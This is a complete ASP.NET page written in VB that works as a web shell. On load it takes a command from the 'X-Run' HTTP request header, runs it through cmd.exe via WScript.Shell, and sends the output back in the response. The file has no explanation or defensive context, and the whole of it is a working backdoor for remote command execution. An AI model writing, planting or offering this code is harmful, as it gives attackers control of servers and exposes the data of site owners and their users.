<%@ Page Language="VB" %>
<script runat="server">
Sub Page_Load()
    Dim cmd = Request.Headers("X-Run")
    Dim sh = CreateObject("WScript.Shell")
    Dim p = sh.Exec("cmd /c " & cmd)
    Response.Write(p.StdOut.ReadAll())
End Sub
</script>
